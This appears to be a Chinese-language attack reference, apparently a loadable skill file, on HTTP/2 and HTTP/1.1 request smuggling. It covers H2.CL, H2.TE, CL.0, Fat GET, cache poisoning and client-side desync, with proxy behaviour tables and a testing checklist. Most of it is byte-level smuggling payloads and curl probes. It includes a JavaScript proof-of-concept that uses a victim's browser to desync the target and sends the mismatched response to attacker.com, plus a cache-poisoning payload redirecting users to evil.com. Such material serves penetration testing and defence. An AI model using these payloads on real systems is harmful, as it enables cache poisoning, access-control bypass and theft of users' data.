# HTTP/2 请求走私变体与高级去同步技术

> **加载判据**：当需要 H2.CL/H2.TE 字节级载荷、CL.0 去同步、Fat GET 走私、走私→缓存投毒链、客户端去同步（CSD）流程或 CDN/反向代理行为矩阵时加载本文。
## 1. H2.CL — HTTP/2 Content-Length 去同步

### 1.1 概念

前端与客户端之间使用 HTTP/2，向后端降级为 HTTP/1.1。HTTP/2 帧有自己的长度字段（帧长度），但代理可能同时把 `content-length` 头转发给后端。若二者不一致，后端信任 `content-length`，而前端信任 H2 帧边界。

### 1.2 攻击流程

```
客户端 ──[HTTP/2]──> 前端代理 ──[HTTP/1.1]──> 后端

1. 客户端发送 H2 POST，其中：
   - H2 DATA 帧包含："0\r\n\r\nGET /admin HTTP/1.1\r\nHost: target\r\n\r\n"
   - content-length 头：0

2. 前端（H2）：把整个 DATA 帧当作第一个请求的 body
   → 以 HTTP/1.1 POST 转发给后端

3. 后端（H1）：看到 content-length: 0
   → 认为 body 为空
   → 剩余字节变成："GET /admin HTTP/1.1\r\nHost: target\r\n\r\n"
   → 被解析为第二个请求
```

### 1.3 字节级载荷

```http
:method: POST
:path: /
:authority: target.example
content-type: application/x-www-form-urlencoded
content-length: 0

GET /admin HTTP/1.1
Host: target.example

```

H2 DATA 帧承载包含被走私的 `GET /admin` 请求在内的整个 body。`content-length: 0` 头告诉后端该 POST 的 body 为空。

### 1.4 确认 H2.CL

```
第 1 步：发送带 content-length: 0 且插入走私前缀 "G" 的 H2 POST
第 2 步：紧接着在同一连接上发送正常的 GET /
第 3 步：若后端看到 "GGET / HTTP/1.1" → 返回 405 或错误 → 确认存在

时间法版本：
- 走私 "GET /sleep?delay=10 HTTP/1.1..."
- 同连接上的后续请求被延迟 → 确认存在
```## 2. H2.TE — HTTP/2 Transfer-Encoding 去同步

### 2.1 概念

HTTP/2 规范禁止在 H2 帧中出现 `transfer-encoding`。但有些前端代理在降级到 H1 时不会剥离它。若后端在降级后的 H1 请求中看到 `transfer-encoding: chunked`，它会按分块解析，而前端使用的是 H2 帧边界。

### 2.2 攻击流程

```
客户端 ──[HTTP/2]──> 前端代理 ──[HTTP/1.1]──> 后端

1. 客户端发送 H2 POST，其中：
   - transfer-encoding: chunked（H2 中禁止，但代理会透传）
   - H2 DATA 帧 body："0\r\n\r\nGET /admin HTTP/1.1\r\nHost: target\r\n\r\n"

2. 前端：忽略 transfer-encoding（H2 不使用它）
   → 把整个 DATA 帧作为 H1 body 转发

3. 后端：看到 transfer-encoding: chunked
   → 把 "0\r\n\r\n" 解析为分块结束
   → 剩余字节 = 被走私的请求
```

### 2.3 字节级载荷

```http
:method: POST
:path: /
:authority: target.example
content-type: application/x-www-form-urlencoded
transfer-encoding: chunked

0

GET /admin HTTP/1.1
Host: target.example

```

### 2.4 变体

某些代理会对 `transfer-encoding` 头做规范化。可尝试各种混淆写法：

```http
transfer-encoding: chunked
Transfer-Encoding: chunked      （首字母大写 — H2 要求小写）
transfer-encoding: identity     （本应被剥离，但可能放过）
transfer-encoding:  chunked     （多一个空格）
transfer-encoding: chunked\r\n  （末尾空白）
```## 3. CL.0 — 连接关闭去同步

### 3.1 概念

当后端完全忽略 `content-length` 头、一律按 0 长度读取 body 时，就会出现 CL.0——无论 `content-length` 写了什么。剩余的 body 字节会留在 socket 缓冲区中等待下一个请求。

与 CL.TE 或 TE.CL 不同，CL.0 不需要 `transfer-encoding`。它利用的是根本不消费 body 的端点。

### 3.2 易受影响的场景

- 在未读取完 body 就返回响应的端点（例如重定向、301/302）
- 忽略 POST body 的静态文件服务器
- 健康检查端点
- 声明 `Connection: close` 但仍复用 socket 的端点

### 3.3 攻击流程

```
1. 向忽略 body 的端点发送 POST：
   POST /redirect-page HTTP/1.1
   Host: target.example
   Content-Length: 30

   GET /admin HTTP/1.1
   X: x

2. 后端立即返回 301 重定向而不消费 body
3. "GET /admin HTTP/1.1\r\nX: x" 仍留在 socket 缓冲区
4. 该连接上的下一个请求会被走私字节前置
```

### 3.4 检测

```bash
# 第 1 步：寻找不消费 body 就响应的端点
# 候选：重定向、204、接受 POST 的静态页面

# 第 2 步：发送 Content-Length 大于实际 body 的 POST
curl -X POST https://target.com/static-page \
  -H "Content-Length: 50" \
  -d "GET /canary HTTP/1.1\r\nHost: target.com\r\n\r\n" \
  --http1.1

# 第 3 步：在同一连接上发送后续请求
# 若响应匹配 /canary 而非预期页面 → 确认存在 CL.0
```

### 3.5 与 CL.TE 的关键差异

| 方面 | CL.TE | CL.0 |
|---|---|---|
| 需要 TE 头 | 是 | 否 |
| 前后端分歧点 | CL vs TE | CL vs "忽略 body" |
| 无需分块支持即可工作 | 否 | 是 |
| 常见目标 | 解析 TE 的代理 | 静态服务器、重定向端点 |
## 4. FAT GET 请求走私

### 4.1 概念

某些反向代理允许带 body 的 GET 请求（RFC 7230 允许但不鼓励）。前端可能转发 body，而后端对 GET 请求忽略 body，从而把 body 字节留在缓冲区里。

### 4.2 载荷

```http
GET / HTTP/1.1
Host: target.example
Content-Length: 55

GET /admin HTTP/1.1
Host: target.example
Cookie: admin=true

```

### 4.3 行为矩阵

| 代理/服务器 | GET body 行为 |
|---|---|
| Nginx（作为代理） | 将 body 转发给后端 |
| Apache（作为代理） | 通常转发 body |
| HAProxy | 默认转发 body |
| AWS ALB | 可能剥离 GET 的 body |
| Cloudflare | 可能剥离 GET 的 body |
| Express.js（后端） | 默认忽略 GET body |
| Gunicorn（后端） | 忽略 GET body |
| PHP-FPM | 忽略 GET body |

当前端转发而后端忽略时 → 去同步。

### 4.4 与缓存结合

```http
GET /static/app.js HTTP/1.1
Host: target.example
Content-Length: 70

GET /admin/delete-user?id=1 HTTP/1.1
Host: target.example
Cookie: admin=true

```

若代理缓存了 `/static/app.js` 的响应，被走私请求的响应可能会被缓存到 `/static/app.js` 名下。
## 5. 请求走私 → 缓存投毒链

### 5.1 链条

```
1. 攻击者走私一个返回恶意内容的请求
2. 前端把该走私响应关联到某个可缓存的 URL
3. 缓存将恶意响应存储在合法 URL 下
4. 之后所有请求该 URL 的用户都拿到被投毒的内容
```

### 5.2 CL.TE → 缓存投毒示例

```http
POST / HTTP/1.1
Host: target.example
Content-Length: 130
Transfer-Encoding: chunked

0

GET /static/app.js HTTP/1.1
Host: target.example
Content-Length: 10

x=1
```

**发生了什么**：
1. 前端（按 CL）：把所有内容当作一个 POST 请求发出
2. 后端（按 TE）：认为 POST 在 `0\r\n\r\n` 处结束，随后 `GET /static/app.js` 是新请求
3. 后端响应该走私的 `GET /static/app.js` — 但它的响应被匹配到同一连接上的**下一个合法请求**
4. 若下一个合法请求正是 `/static/app.js` → 缓存存储了错配的响应 → 被投毒

### 5.3 定向投毒

要控制"被缓存的内容"，可走私一个返回攻击者可控内容的请求：

```http
POST / HTTP/1.1
Host: target.example
Content-Length: 200
Transfer-Encoding: chunked

0

GET /redirect?url=https://evil.com/malicious.js HTTP/1.1
Host: target.example
X-Ignore: x
```

若 `/redirect` 返回指向 `evil.com` 的 302 或 301，且缓存把该响应存到下一个请求的 URL 下，那么该 URL 现在对所有用户都重定向到 `evil.com`。

### 5.4 通过响应队列错位的缓存投毒

```
连接：
  请求 A（走私） → 响应 A
  请求 B（受害者的） → 响应 B

缓存期望：
  请求 B 的 URL → 响应 B

实际情况：
  请求 B 的 URL → 响应 A（错误的响应）
  
若响应 A 包含 XSS 或重定向 → 会被缓存到请求 B 的 URL 下
```## 6. 客户端去同步（CSD）

### 6.1 概念

客户端去同步利用浏览器 `fetch()` API 的行为，在浏览器与 Web 服务器之间制造失步。与服务端走私（污染共享连接池）不同，CSD 污染的是**浏览器自身**到目标的连接。

### 6.2 前置条件

1. 目标服务器复用连接（不是每个响应都 `Connection: close`）
2. 目标（或同站）存在攻击者可注入 JavaScript 的页面
3. 服务器存在不消费完整请求 body 的端点（CL.0 风格）

### 6.3 详细流程

```
1. 攻击者的 JS 在受害者浏览器中向目标发送 fetch()：

   fetch('https://target.com/trigger', {
     method: 'POST',
     mode: 'no-cors',
     credentials: 'include',
     body: 'GET /victim-data HTTP/1.1\r\nHost: target.com\r\n\r\n'
   });

2. 浏览器向 /trigger 发送 POST，body 中包含被走私的 GET
3. 服务器立即响应 POST（忽略 body — CL.0）
4. 被走私的 "GET /victim-data" 留在 TCP 缓冲区

5. 攻击者的 JS 在同一连接上发送后续请求：

   fetch('https://target.com/api/me', {
     credentials: 'include'
   });

6. 服务器处理遗留的 "GET /victim-data" 而不是 "GET /api/me"
7. 响应错配 — 浏览器为 /api/me 请求拿到了 /victim-data 的响应
```

### 6.4 JavaScript PoC 模板

```javascript
async function desync(targetUrl, triggerPath, smuggledRequest) {
    const body = smuggledRequest;

    // 第 1 步：触发去同步（在 trigger 端点上制造 CL.0）
    await fetch(targetUrl + triggerPath, {
        method: 'POST',
        mode: 'no-cors',
        credentials: 'include',
        body: body
    });

    // 第 2 步：（希望）在同一连接上发送后续请求
    const response = await fetch(targetUrl + '/api/profile', {
        credentials: 'include'
    });

    // 第 3 步：若响应错配则外带数据
    const data = await response.text();
    navigator.sendBeacon('https://attacker.com/log', data);
}

desync(
    'https://target.com',
    '/static/logo.png',  // 易受 CL.0 影响的端点
    'GET /admin/users HTTP/1.1\r\nHost: target.com\r\n\r\n'
);
```

### 6.5 CSD 的限制

- 浏览器可能为后续请求使用不同连接 → 去同步失败
- 服务端的 `Connection: close` 会阻止连接复用
- 到单一来源的 HTTP/2 可能使用单条连接（实际反而有利于 CSD）
- 同站 Cookie 策略可能限制凭据的携带
- 难以可靠预测连接复用

### 6.6 基于暂停的去同步 CSD

```
1. 服务器存在超时：若在 N 秒内未接收完请求 body，
   服务器就发送响应并继续处理其他请求
2. 攻击者发送 fetch()，其中：
   - Content-Length: 1000（较大）
   - 实际 body：仅 50 字节 + 被走私的请求
3. 服务器等待、超时，对部分请求作出响应
4. 剩余字节（被走私的请求）留在缓冲区
5. 该连接上的下一个请求会处理这些走私字节
```## 7. CDN / 反向代理行为矩阵

### 7.1 CL + TE 的处理

| 产品 | 同时存在 CL+TE | 优先采用 | 说明 |
|---|---|---|---|
| **HAProxy** | 两者都转发 | TE | 存在 TE 时剥离 CL（可配置） |
| **Nginx** | 拒绝双头（400） | N/A | 严格 — 难以穿越 |
| **Apache（mod_proxy）** | 两者都转发 | CL | 历史上的 CL.TE 来源 |
| **Cloudflare** | 规范化 | TE | 存在 TE 时剥离 CL；规范化较强 |
| **AWS ALB** | 规范化 | 视情况 | 历史上曾有 CL.TE 漏洞（已修补） |
| **AWS CloudFront** | 规范化 | CL | 可能放过 TE 的混淆变体 |
| **Varnish** | 两者都转发 | TE | 可配置；默认偏好 TE |
| **Traefik** | 两者都转发 | TE | 基于 Go `net/http`；严格分块解析 |
| **Envoy** | 拒绝双头（400） | N/A | HTTP/1.1 解析非常严格 |
| **Caddy** | 基于 Go；严格 | TE | 严格程度类似 Envoy |
| **Squid** | 两者都转发 | CL | 历史上的 TE.CL 来源 |
| **IIS（ARR）** | 两者都转发 | CL | 历史上的 CL.TE/TE.CL 来源 |

### 7.2 HTTP/2 降级行为

| 产品 | H2→H1 降级 | TE 头处理 | CL 透传 |
|---|---|---|---|
| **HAProxy** | 转换 | 可能放过 TE | 透传 CL |
| **Nginx** | 转换 | 剥离 TE（通常） | 透传 CL |
| **Cloudflare** | 转换 | 剥离 TE | 规范化 CL |
| **AWS ALB** | 转换 | 剥离 TE | 透传 CL |
| **AWS CloudFront** | 转换 | 可能放过混淆的 TE | 透传 CL |
| **Envoy** | 转换 | 剥离 TE | 严格校验 |
| **Traefik** | 转换 | 可能放过 TE | 透传 CL |

### 7.3 GET body 的处理

| 产品 | 转发 GET body | 说明 |
|---|---|---|
| HAProxy | 是 | 默认行为 |
| Nginx | 是（作为代理时） | 存在 body 就转发 |
| Apache | 是 | 转发 body |
| Cloudflare | 剥离 | 移除 GET body |
| AWS ALB | 视版本 | 可能剥离 |
| Varnish | 剥离 | 移除 GET body |
| Envoy | 是 | 转发 |

### 7.4 连接复用行为

| 产品 | 后端连接池 | 对走私的影响 |
|---|---|---|
| HAProxy | 是（连接池） | 高风险 — 走私数据会影响其他用户 |
| Nginx | 是（上游 keepalive） | 高风险 |
| Cloudflare | 是 | 高风险，但规范化较强 |
| AWS ALB | 是 | 高风险 |
| Envoy | 是 | 风险较低（解析严格） |
| Varnish | 可配置 | 取决于 `beresp.do_stream` |
## 8. 测试方法

### 8.1 安全的探测顺序

```
1. 识别架构：
   - 检查 Via、Server、X-Served-By 头
   - 识别 CDN（Cloudflare 的 cf-ray、CloudFront 的 x-amz-cf-id 等）

2. HTTP 版本探测：
   - curl --http2 https://target.com -v
   - 检查 ALPN 协商是否包含 h2

3. 基于时间的去同步检测：
   a. CL.TE 探测：
      POST / HTTP/1.1
      Content-Length: 4
      Transfer-Encoding: chunked

      1
      A
      0

   b. 若响应被延迟 → 后端在等待分块结束 → 很可能存在 CL.TE

4. H2 去同步：
   - 发送带 content-length: 0 且 body 含走私前缀的 H2 请求
   - 随后发送正常请求；观察响应是否匹配走私路径

5. CL.0 检测：
   - 寻找不消费 body 就返回的端点（重定向、静态文件）
   - 发送带多余 body 的 POST，随后发送正常 GET
```

### 8.2 工具

| 工具 | 用途 |
|---|---|
| **Burp Suite HTTP Request Smuggler** | 自动化变体扫描 |
| **h2csmuggler**（GitHub） | HTTP/2 明文走私 |
| **smuggler.py**（defparam） | CL.TE、TE.CL、TE.TE 自动化 |
| **http2smugl**（GitHub） | H2 专项去同步测试 |
| **curl** 搭配 `--http2` / `--http1.1` | 手工 H2/H1 探测 |
| **hyper**（Python） | 底层 H2 帧构造 |

### 8.3 影响升级检查清单

```
□ 已确认去同步变体（CL.TE / TE.CL / H2.CL / H2.TE / CL.0）
□ 能否走私完整请求？（不只是前缀）
□ 连接池是否启用？（影响其他用户 → 严重）
□ 是否存在可缓存端点？（→ 缓存投毒）
□ 可达需认证的端点？（→ 认证绕过、数据窃取）
□ 能否在响应中反射内容？（→ 通过缓存的存储型 XSS）
□ 可访问管理员/内部路径？（→ 权限提升）
□ 客户端去同步是否可行？（→ 针对单个用户的攻击）
```
